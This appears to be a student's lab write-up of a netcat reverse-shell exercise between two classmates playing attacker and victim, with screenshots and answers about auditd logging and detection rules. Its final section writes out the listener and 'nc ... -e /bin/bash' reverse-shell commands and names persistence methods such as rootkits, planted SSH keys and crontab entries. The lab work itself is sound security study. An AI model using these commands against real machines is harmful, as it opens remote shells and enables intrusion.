Deliverable 1  
This is a screenshot of my rules for netcat.  
<img width="530" height="202" alt="{B08047C3-CEE8-4B91-9C9E-CA09AD5AECE8}" src="https://github.com/user-attachments/assets/86b03cad-32fd-40c1-9afd-60817b928b54" />  
  
Deliverable 2  
This is my screenshot of being Bob, and seeing Nad's message. (Who is Eve)    
<img width="531" height="122" alt="{396357A3-41B4-49AE-9611-6894C96F7F1B}" src="https://github.com/user-attachments/assets/5a993eae-6e79-4091-8681-2d26f1d73ac6" />  
  
Deliverable 3  
This is my screenshot of being Eve. I ran the command "hostname" on Nad's (Bob) terminal.  
<img width="528" height="69" alt="{A67B4F5B-2225-4813-8C89-FE0FE43F59CA}" src="https://github.com/user-attachments/assets/0bfa5189-8857-40a0-9dfd-72c8d3a34155" />  
  
Deliverable 4  
This is my screenshot of being Eve. I ran the command "ifconfig" on Nad's (Bob) terminal  
<img width="523" height="283" alt="{B68D7E2A-AE79-48D0-AD62-B9A00F18339B}" src="https://github.com/user-attachments/assets/eaa99e70-3d1f-4b48-8355-5fa6336fea6a" />
  
Deliverable 5  
This is my screenshot of being Eve. I created a text file called "FakeEvidenceHere" and inserted password information. I then ran the command "cat" on the text file to display it on my screen.  
<img width="501" height="66" alt="{9C79A922-14E9-4718-B40B-7E173DC33596}" src="https://github.com/user-attachments/assets/8eea2c9d-d653-424d-ba08-5e65385afe0d" />  
  
Deliverable 6  
This is my screenshot of being Eve. I presented my message to Nad's (Bob) computer.  
<img width="481" height="61" alt="{B8448797-A5DA-4A9A-A060-1383F2AD7576}" src="https://github.com/user-attachments/assets/5fbee6c1-ee4f-426d-9338-fa8d33eb9c1d" />
  
Deliverable 7  
This is my screenshot of being Bob. Nad (Eve) ran the command "hostname" on my machine.  
<img width="530" height="91" alt="{D2F594CC-571C-49D0-AFE5-4E23A22069EE}" src="https://github.com/user-attachments/assets/fb2374be-018d-44e6-b6fe-a1b67c93608f" />
  
Deliverable 8  
This is my screenshot of being Bob. Nad (Eve) ran the command "ifconfig" on my machine.  
<img width="448" height="77" alt="{E441CA48-B469-43EB-8E33-87B83D1E35B8}" src="https://github.com/user-attachments/assets/f4cf3db2-2b30-4c1d-9db3-59a792ac7281" />
  
Deliverable 9  
This is my screenshot of being Bob. Nad (Eve) created a text file named "FakeEvidenceHere.txt". I concatenated the text file to show the contents of the file.
<img width="367" height="99" alt="{2EE79912-A71C-41EA-8C6B-FB3D60D1140F}" src="https://github.com/user-attachments/assets/8a8186ae-7640-4f34-8ffc-03270bc14aaa" />
  
Deliverable 10  
This is the screenshot of my 3 logs. (the last one is shortened because of how long it was  
<img width="809" height="579" alt="{5A5E5E0D-54D3-4C8A-A982-689BEC7B0FB1}" src="https://github.com/user-attachments/assets/6b3e6b37-15c0-4e7a-9f14-fc31b61ffcb5" />
  
Deliverable 11  
1: When you run "nc -lvp 8001" on the attacker's computer, netcat opens a port and waits for a connection to occur. When the victim of this attack runs the "nc "ip address" 8001", it connects to that port. After the connection is established, netcat bridges the connection between machines. If the victim runs the "nc "ip address" 8001 -e /bin/bash" command, the shell then runs on the victim's machine, and the attacker only sees the output, where they can then type commands remotely. 
2: Without the "-e" its only a text channel, and commands cannot be run. With the "-e /bin/bash" part of the command, netcat executes bash commands and puts them into the victim's network as if they were typing them on their machine.  
3: When the attacker uses the "echo "password is 1337"> FakeEvidenceHere.txt" command, it shows the attacker has the capability of executing commands. The file is created in the current directory that is on the victim's machine   
4: You could install a rootkit. You could leave an SSH key to log in without needing a password. You could add a crontab entry that reestablishes the shell on reboot.   
5: It captures the time which records exactly when the bash command was executed, and its valuable because you could correlate one attack with others based on the time. The UID is recorded that ran the command, it could provide a clue on what accounts are compromised. It tracks the PID of the bash, and you can use this to identify any child processes that were spawned by the shell. The PPID is also recorded, which could indicate that (in our case) netcat was a contributor and a shell may have been spawned.  
6: yes the current rules would detect it because the first rule monitors for executions of /bin/bash via the execve syscall, regardless of the port. I would add a rule that monitors for netcat itself or add rules for other shell binaries.  
